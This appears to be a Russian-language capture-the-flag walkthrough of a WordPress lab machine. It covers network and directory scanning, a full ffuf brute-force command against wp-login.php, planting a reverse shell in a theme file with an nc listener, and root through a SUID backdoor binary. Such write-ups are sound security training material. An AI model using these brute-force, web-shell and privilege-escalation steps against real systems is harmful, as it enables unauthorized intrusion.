Цель - Найти флаг, получить права доступа пользователя root(сложность: Medium)

Решение:

1.Узнаём IP адрес жертвы:
```bash
    sudo netdiscover -r 10.0.2.0/24
```
10.0.2.27

2.Сканируем порты жертвы:
```bash
  nmap -sS -sC -sV -p- -v 10.0.2.27 -oN HackPressCTF_nmap
```
```bash
  Nmap scan report for 10.0.2.27
  Host is up (0.00030s latency).
  Not shown: 65533 closed tcp ports (reset)
  PORT   STATE SERVICE VERSION
  22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.7 (Ubuntu Linux; protocol 2.0)
  | ssh-hostkey: 
  |   2048 2c:04:32:51:5b:08:cb:26:09:68:9b:bb:26:0d:df:c0 (RSA)
  |   256 15:11:fb:fb:e2:23:5f:f2:e8:76:a0:e8:11:df:2d:48 (ECDSA)
  |_  256 cd:6f:20:72:39:51:6f:6c:eb:1c:da:e7:86:ce:f3:d6 (ED25519)
  80/tcp open  http    Apache httpd 2.4.29
  | http-title: \xD0\x9C\xD0\xB0\xD1\x80\xD0\xBA\xD1\x83\xD1\x81 \xD0\x90\xD0\xB2\xD1\x80\xD0\xB5\xD0\xBB\xD0\xB8\xD0\xB9 \xD0\xB8 \xD0\xBA\xD0\xB8\xD0\xB1\xD0\xB5\xD1\x80\xD0\xB1\xD0\xB5\xD0\xB7\xD0\xBE\xD0\xBF\xD0\xB0\xD1\x81\xD0\xBD\xD0\xBE\xD1\x81\xD1...
  |_Requested resource was http://10.0.2.27/index.php/2024/09/25/hello-world/
  |_http-generator: WordPress 6.6.2
  |_http-server-header: Apache/2.4.29 (Ubuntu)
  | http-methods: 
  |_  Supported Methods: GET HEAD POST OPTIONS
  MAC Address: 08:00:27:1A:1E:00 (Oracle VirtualBox virtual NIC)
  Service Info: Host: 10.0.2.27; OS: Linux; CPE: cpe:/o:linux:linux_kernel
  
  Read data files from: /usr/share/nmap
  Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
  # Nmap done at Thu Aug 13 02:51:15 2026 -- 1 IP address (1 host up) scanned in 18.76 seconds
```

3.Зайдём на http:
http://10.0.2.27/index.php/2024/09/25/hello-world/
<img width="1920" height="947" alt="image" src="https://github.com/user-attachments/assets/56b81100-a2e1-4ea3-ac78-0c7c5a8294c7" />
Ничего интересного, просто страница с информацией

4.Пробрутим этот http:
```bash
  sudo gobuster dir --url http://10.0.2.27/ --wordlist /usr/share/wordlists/dirb/common.txt -x txt,php,log,bmp,html -k
  [sudo] password for root: 
  ===============================================================
  Gobuster v3.8.2
  by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
  ===============================================================
  [+] Url:                     http://10.0.2.27/
  [+] Method:                  GET
  [+] Threads:                 10
  [+] Wordlist:                /usr/share/wordlists/dirb/common.txt
  [+] Negative Status codes:   404
  [+] User Agent:              gobuster/3.8.2
  [+] Extensions:              txt,php,log,bmp,html
  [+] Timeout:                 10s
  ===============================================================
  Starting gobuster in directory enumeration mode
  ===============================================================
  .hta                 (Status: 403) [Size: 274]
  .hta.php             (Status: 403) [Size: 274]
  .hta.log             (Status: 403) [Size: 274]
  .hta.html            (Status: 403) [Size: 274]
  .htaccess.bmp        (Status: 403) [Size: 274]
  .htaccess.log        (Status: 403) [Size: 274]
  .hta.bmp             (Status: 403) [Size: 274]
  .htaccess.php        (Status: 403) [Size: 274]
  .htaccess.txt        (Status: 403) [Size: 274]
  .htaccess.html       (Status: 403) [Size: 274]
  .htpasswd.html       (Status: 403) [Size: 274]
  .htaccess            (Status: 403) [Size: 274]
  .htpasswd.txt        (Status: 403) [Size: 274]
  .htpasswd            (Status: 403) [Size: 274]
  .hta.txt             (Status: 403) [Size: 274]
  .htpasswd.php        (Status: 403) [Size: 274]
  .htpasswd.bmp        (Status: 403) [Size: 274]
  .htpasswd.log        (Status: 403) [Size: 274]
  index.html           (Status: 200) [Size: 10918]
  index.html           (Status: 200) [Size: 10918]
  info.php             (Status: 200) [Size: 91238]
  info.php             (Status: 200) [Size: 91074]
  index.php            (Status: 301) [Size: 410] [--> http://10.0.2.27/]
  index.php            (Status: 301) [Size: 410] [--> http://10.0.2.27/]
  javascript           (Status: 301) [Size: 311] [--> http://10.0.2.27/javascript/]
  license.txt          (Status: 200) [Size: 19903]
  readme.html          (Status: 200) [Size: 7425]
  server-status        (Status: 403) [Size: 274]
  wp-admin             (Status: 301) [Size: 309] [--> http://10.0.2.27/wp-admin/]
  wp-content           (Status: 301) [Size: 311] [--> http://10.0.2.27/wp-content/]
  wp-includes          (Status: 301) [Size: 312] [--> http://10.0.2.27/wp-includes/]
  wp-settings.php      (Status: 500) [Size: 0]
  wp-config.php        (Status: 200) [Size: 410]
  wp-blog-header.php   (Status: 200) [Size: 410]
  wp-cron.php          (Status: 200) [Size: 410]
  wp-links-opml.php    (Status: 200) [Size: 634]
  wp-load.php          (Status: 200) [Size: 410]
  wp-mail.php          (Status: 403) [Size: 2907]
  wp-login.php         (Status: 200) [Size: 4973]
  wp-signup.php        (Status: 302) [Size: 410] [--> http://10.0.2.27/wp-login.php?action=register]
  wp-trackback.php     (Status: 200) [Size: 545]
  xmlrpc.php           (Status: 405) [Size: 42]
  xmlrpc.php           (Status: 405) [Size: 42]
  Progress: 27678 / 27678 (100.00%)
  ===============================================================
  Finished
  ===============================================================
```
Отлично, мы нашли wp-signup.php. Это страница входа. Посмотрим откуда:
<img width="1920" height="947" alt="image" src="https://github.com/user-attachments/assets/e4609ae7-6236-4f00-b299-bac0f14c2246" />
Но нам не известен ни логин, ни пароль. С помощью ИИ можно поискать специальные url, на которых мог быть логин, но я выбрал попробовать поискать автора поста через страницу разработчика(можно попробовать найти по 'post','author','post-author' и тд):
<img width="1920" height="947" alt="image" src="https://github.com/user-attachments/assets/179b8013-243f-41ea-bed7-5db32086d124" />
Итак, мы нашли автора поста - 'gh0st'

5.Пробрутим, с помощью ffuf, вход на страницу по пользователю gh0st:
```bash
  ffuf -u http://10.0.2.27/wp-login.php \
       -X POST \
       -d "log=gh0st&pwd=FUZZ&wp-submit=Log+In" \
       -H "Content-Type: application/x-www-form-urlencoded" \
       -w /usr/share/wordlists/rockyou.txt:FUZZ \
       -fr "The password you entered" \
       -fr "Invalid username" \
       -fr "Error:" \
       -c \
       -t 100 \
       -s
  batman
  ^CCaught keyboard interrupt (Ctrl-C)
```
И вот, спустя некоторое время, мы нашли пароль который подошёл - 'batman'

6.Входим в wordpress:
<img width="1920" height="947" alt="image" src="https://github.com/user-attachments/assets/92dac723-0936-419d-af64-d69f9639e7e5" />
Теперь нужно найти способ проникнуть в систему используя какие либо уязвимости. Я пробую сначала найти что-то типо '*404.php'. И когда я залез всё просматривать нашёл кое-что интересное. Заходим в Tools -> Theme File Editor -> inc -> patterns -> hidden-404.php и вставляем туда ревёрс шелл:
<img width="1920" height="947" alt="image" src="https://github.com/user-attachments/assets/12d7f63f-b482-4901-a05c-c754e351d4c8" />
Перед загрузкой скрипта подключаем на атакующей машине слушатель:
```bash
  nc -lvnp 9001
```
Итог:
```bash
  listening on [any] 9001 ...
  connect to [10.0.2.15] from (UNKNOWN) [10.0.2.27] 52844
  /bin/sh: 0: can't access tty; job control turned off
  $
```

7.Сделаем удобный интерфейс TTY:
```bash
  $ python3 -c 'import pty; pty.spawn("/bin/bash")'
  www-data@ctf:/var/www/html/wp-admin$ whoami
  whoami
  www-data
  www-data@ctf:/var/www/html/wp-admin$ id
  id
  uid=33(www-data) gid=33(www-data) groups=33(www-data)
  www-data@ctf:/var/www/html/wp-admin$ pwd
  pwd
  /var/www/html/wp-admin
```
Пробуем найти файлы с SUID-битами:
```bash
  www-data@ctf:/var/www/html/wp-admin$ find / -perm -4000 -type f 2>/dev/null
  find / -perm -4000 -type f 2>/dev/null
  /bin/ping
  /bin/mount
  /bin/fusermount
  /bin/umount
  /bin/su
  /usr/bin/passwd
  /usr/bin/newgidmap
  /usr/bin/pkexec
  /usr/bin/traceroute6.iputils
  /usr/bin/chfn
  /usr/bin/newgrp
  /usr/bin/chsh
  /usr/bin/sudo
  /usr/bin/gpasswd
  /usr/bin/newuidmap
  /usr/bin/at
  /usr/lib/snapd/snap-confine
  /usr/lib/openssh/ssh-keysign
  /usr/lib/policykit-1/polkit-agent-helper-1
  /usr/lib/dbus-1.0/dbus-daemon-launch-helper
  /usr/lib/eject/dmcrypt-get-device
  /usr/lib/x86_64-linux-gnu/lxc/lxc-user-nic
  /snap/core/backdoor
  /snap/core/17292/bin/mount
  /snap/core/17292/bin/ping
  /snap/core/17292/bin/ping6
  /snap/core/17292/bin/su
  /snap/core/17292/bin/umount
  /snap/core/17292/usr/bin/chfn
  /snap/core/17292/usr/bin/chsh
  /snap/core/17292/usr/bin/gpasswd
  /snap/core/17292/usr/bin/newgrp
  /snap/core/17292/usr/bin/passwd
  /snap/core/17292/usr/bin/sudo
  /snap/core/17292/usr/lib/dbus-1.0/dbus-daemon-launch-helper
  /snap/core/17292/usr/lib/openssh/ssh-keysign
  /snap/core/17292/usr/lib/snapd/snap-confine
  /snap/core/17292/usr/sbin/pppd
  /snap/core/17200/bin/mount
  /snap/core/17200/bin/ping
  /snap/core/17200/bin/ping6
  /snap/core/17200/bin/su
  /snap/core/17200/bin/umount
  /snap/core/17200/usr/bin/chfn
  /snap/core/17200/usr/bin/chsh
  /snap/core/17200/usr/bin/gpasswd
  /snap/core/17200/usr/bin/newgrp
  /snap/core/17200/usr/bin/passwd
  /snap/core/17200/usr/bin/sudo
  /snap/core/17200/usr/lib/dbus-1.0/dbus-daemon-launch-helper
  /snap/core/17200/usr/lib/openssh/ssh-keysign
  /snap/core/17200/usr/lib/snapd/snap-confine
  /snap/core/17200/usr/sbin/pppd
```
Мы нашли ооочень интересный файл - /snap/core/backdoor
```bash
  www-data@ctf:/var/www/html/wp-admin$ file /snap/core/backdoor
  file /snap/core/backdoor
  /snap/core/backdoor: setuid ELF 64-bit LSB shared object, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 3.2.0, BuildID[sha1]=879ae80390b332e2f6c2e96651d8de132c8bdc09, not stripped
```
/snap/core/backdoor — это setuid ELF-файл, который позволяет получить root-доступ. Запуск бэкдора предоставляет шелл с правами root.
Запустим его и получим root:
```bash
  www-data@ctf:/var/www/html/wp-admin$ /snap/core/backdoor
  /snap/core/backdoor
  # id
  id
  uid=0(root) gid=33(www-data) groups=33(www-data)
  # whoami
  whoami
  root
  # sudo -l
  sudo -l
  Matching Defaults entries for root on ctf:
      env_reset, mail_badpass,
      secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin
  
  User root may run the following commands on ctf:
      (ALL : ALL) ALL
  # cd /root
  cd /root
  # cat root.txt
  cat root.txt
  
  
   _     _             _     ______                      
  (_)   (_)           | |   (_____ \                     
   _______ _____  ____| |  _ _____) )___ _____  ___  ___ 
  |  ___  (____ |/ ___) |_/ )  ____/ ___) ___ |/___)/___)
  | |   | / ___ ( (___|  _ (| |   | |   | ____|___ |___ |
  |_|   |_\_____|\____)_| \_)_|   |_|   |_____|___/(___/ 
                         CTF{H4Ck_Pr3SS!!}
```
Вот мы получили права доступа пользователя root и нашли наш флаг)
